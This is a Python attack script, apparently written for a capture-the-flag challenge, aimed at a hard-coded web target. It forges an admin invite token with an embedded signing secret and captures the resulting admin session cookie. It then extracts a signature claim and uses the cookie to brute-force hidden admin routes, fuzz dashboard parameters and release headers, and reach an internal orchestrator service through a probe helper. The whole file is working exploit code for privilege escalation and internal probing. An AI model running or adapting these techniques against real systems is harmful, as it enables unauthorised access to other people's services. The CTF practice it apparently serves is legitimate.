import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from invite_client import make_invite, post
from probe_client import probe
B="http://20.207.193.56:8796"
SECRET="88ba75c2c7def080307f3cdbb09e9845e0cac6469055f17c"
# 1. mint fresh admin
p={"email":"agent72@example.com","role":"admin","scope":"backoffice","exp":int(time.time())+7200}
st,h,body=post(make_invite(p))
sc=h.get("Set-Cookie","")
ADMIN=sc.split("ct_session=")[1].split(";")[0]
open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt','w').write(ADMIN)
claims=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))
SIG=claims["adm_sig"]
print("fresh admin minted; claims",claims, flush=True)
time.sleep(0.8)
def get(path, cookie=ADMIN, extra_headers=None):
    hdr={"Cookie":"ct_session="+cookie}
    if extra_headers: hdr.update(extra_headers)
    req=urllib.request.Request(B+path, headers=hdr)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(500)
    except urllib.error.HTTPError as e: return e.code, e.read(500)
    except Exception as e: return -1, str(e)[:100].encode()
print("== adm_sig path/query tests (edge, admin cookie) ==", flush=True)
cands=[f"/room/{SIG}",f"/decisions/{SIG}",f"/backoffice/{SIG}",f"/admin/{SIG}",f"/boardroom/{SIG}",f"/control-room/{SIG}",f"/api/room/{SIG}",f"/api/decisions/{SIG}",f"/api/backoffice/{SIG}",f"/api/invite/{SIG}",f"/room?adm_sig={SIG}",f"/decisions?adm_sig={SIG}",f"/backoffice?adm_sig={SIG}",f"/admin?adm_sig={SIG}",f"/api/backoffice?adm_sig={SIG}",f"/api/room?adm_sig={SIG}"]
for c in cands:
    st,body=get(c)
    if st!=404 and b"404 Not Found" not in body:
        print("HIT",c,st,body[:200],flush=True)
    time.sleep(0.7)
print("== adm_sig tests on orchestrator via probe ==", flush=True)
for c in [f"/room/{SIG}",f"/decisions/{SIG}",f"/backoffice/{SIG}",f"/admin/{SIG}",f"/room?adm_sig={SIG}",f"/decisions?adm_sig={SIG}",f"/backoffice?adm_sig={SIG}"]:
    st,b=probe("http://orchestrator:9000"+c, ADMIN)
    if '"status":404' not in b and "404 Not Found" not in b:
        print("ORCH HIT",c,st,b[:200],flush=True)
    time.sleep(0.7)
print("== dashboard query params with admin ==", flush=True)
for q in ["?admin=1","?view=backoffice","?backoffice=1","?room=1","?as=admin","?role=admin","?format=json","?debug=1"]:
    st,body=get("/dashboard"+q)
    if b"404 Not Found" not in body and (len(body)!=709 or q==""):
        print("DASH DIFF",q,st,len(body),body[:150],flush=True)
    time.sleep(0.6)
print("== X-Release request header variants on / and /dashboard ==", flush=True)
for rel in ["continuum-2026.12-ga","continuum-2026.12-preview","continuum-2026.12-canary","continuum-2026.12-internal","preview","internal"]:
    for path in ["/","/dashboard"]:
        st,body=get(path, extra_headers={"X-Release":rel})
        print("XREL",rel,path,st,len(body),body[:60],flush=True)
        time.sleep(0.6)
print("DONE")
